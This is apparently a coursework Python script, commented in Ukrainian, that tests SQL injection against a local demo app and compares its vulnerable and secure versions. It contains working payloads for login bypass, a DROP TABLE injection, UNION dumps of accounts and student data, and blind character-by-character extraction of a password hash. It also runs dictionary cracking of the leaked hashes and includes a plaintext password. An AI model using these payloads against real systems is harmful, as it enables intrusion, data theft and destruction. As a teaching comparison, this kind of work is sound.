# -*- coding: utf-8 -*-
"""
Автоматизоване тестування SQL-ін'єкцій для обох версій застосунку
(аналог простого сканера на кшталт SQLMap). Запускати при працюючому app.py.
"""
import hashlib
import html
import re
import urllib.parse
import urllib.request
from http.cookiejar import CookieJar

BASE = "http://127.0.0.1:5000"


def get(path, **params):
    url = BASE + path + "?" + urllib.parse.urlencode(params)
    return urllib.request.urlopen(url).read().decode()


def post(path, **data):
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(CookieJar()))
    return opener.open(BASE + path, urllib.parse.urlencode(data).encode()).read().decode()


def rows(page):
    return [[html.unescape(c) for c in re.findall(r"<td>(.*?)</td>", r)]
            for r in re.findall(r"<tr>(<td>.*?)</tr>", page, re.S)]


def login_result(page):
    m = re.search(r"Вхід виконано як <b>(.*?)</b> \(роль: <b>(.*?)</b>", page)
    if m:
        return f"УВІЙШОВ як {m.group(1)} ({m.group(2)})"
    m = re.search(r'class="err">(.*?)</div>', page, re.S)
    return html.unescape(m.group(1).strip()) if m else "?"


def search_result(page):
    m = re.search(r'class="err">(.*?)</div>', page, re.S)
    if m:
        return html.unescape(m.group(1).strip())
    return f"{len(rows(page))} рядків"


LOGIN_TESTS = [
    ("Звичайний вхід", "piskunov", "Sasha_15042004"),
    ("Обхід автентифікації (коментар)", "admin' --", "будь-що"),
    ("Тавтологія OR 1=1", "' OR '1'='1' --", "будь-що"),
    ("Кілька запитів (DROP TABLE)", "admin'; DROP TABLE users; --", "x"),
]
SEARCH_TESTS = [
    ("Звичайний пошук", "Петр"),
    ("Помилка синтаксису (error-based)", "'"),
    ("Тавтологія OR 1=1", "' OR 1=1 --"),
    ("UNION: облікові записи", "' UNION SELECT id,username,password_hash,role,student_id,'—' FROM users --"),
    ("UNION: схема БД", "' UNION SELECT 1,name,sql,'','','' FROM sqlite_master --"),
    ("UNION: приховані дані", "' UNION SELECT id,surname||' '||name,birth_date,phone,avg_grade,email FROM students --"),
    ("Лапки, що проходять фільтр", "' OR 'a' LIKE 'a"),
]


def main():
    print("=" * 78)
    print("1. АВТОРИЗАЦІЯ (/login)")
    print(f"{'Тест':36}{'Вразлива версія':32}Захищена версія")
    for title, u, p in LOGIN_TESTS:
        v = login_result(post("/vuln/login", username=u, password=p))
        s = login_result(post("/secure/login", username=u, password=p))
        print(f"{title:36}{v[:31]:32}{s}")
        print(f"   логін: {u}")
    print("=" * 78)
    print("2. ПОШУК (/search)")
    print(f"{'Тест':36}{'Вразлива версія':32}Захищена версія")
    for title, q in SEARCH_TESTS:
        v = search_result(get("/vuln/search", q=q))
        s = search_result(get("/secure/search", q=q))
        print(f"{title:36}{v[:31]:32}{s}")
        print(f"   q = {q}")

    print("=" * 78)
    print("3. ВИТІК ДАНИХ ЧЕРЕЗ UNION (вразлива версія)")
    leak = rows(get("/vuln/search", q=SEARCH_TESTS[3][1]))
    users = [r for r in leak if len(r[2]) == 64]
    for r in users:
        print(f"   {r[1]:10} роль={r[3]:8} sha256={r[2][:24]}...")
    hidden = [r for r in rows(get("/vuln/search", q=SEARCH_TESTS[5][1]))
              if re.match(r"\d\d\.\d\d\.\d{4}$", r[2])]
    for r in hidden[:4]:
        print(f"   {r[1]:22} д.н. {r[2]}  тел. {r[3]}  бал {r[4]}")

    print("=" * 78)
    print("4. СЛІПА ІН'ЄКЦІЯ (boolean-based): хеш пароля admin посимвольно")
    found, requests = "", 0
    for pos in range(1, 9):
        for ch in "0123456789abcdef":
            requests += 1
            q = (f"Піскунов' AND substr((SELECT password_hash FROM users WHERE "
                 f"username='admin'),{pos},1)='{ch}' --")
            if len(rows(get("/vuln/search", q=q))) == 1:
                found += ch
                break
    print(f"   перші 8 символів хешу: {found} (за {requests} запитів, без виводу самих даних)")
    print(f"   на захищеній версії той самий запит: {search_result(get('/secure/search', q=q))}")

    print("=" * 78)
    print("5. ПІДБІР ВИТЕЧЕНИХ ХЕШІВ ЗА СЛОВНИКОМ З ПЕРСОНАЛЬНИХ ДАНИХ")
    names = {"sasha": "15042004", "oleksandr": "15042004", "piskunov": "15042004",
             "timur": "02092004", "petrov": "02092004", "maria": "21012005"}
    cands = set()
    for n, d in names.items():
        for v in (n, n.capitalize()):
            for tail in (d, d[-4:], d[:4], "_" + d, "_" + d[-4:]):
                cands.add(v + tail)
    for r in users:
        hit = next((c for c in cands if hashlib.sha256(c.encode()).hexdigest() == r[2]), None)
        print(f"   {r[1]:10} -> {'ПАРОЛЬ ЗНАЙДЕНО: ' + hit if hit else 'не знайдено'}")
    print(f"   перевірено {len(cands)} кандидатів")


if __name__ == "__main__":
    main()
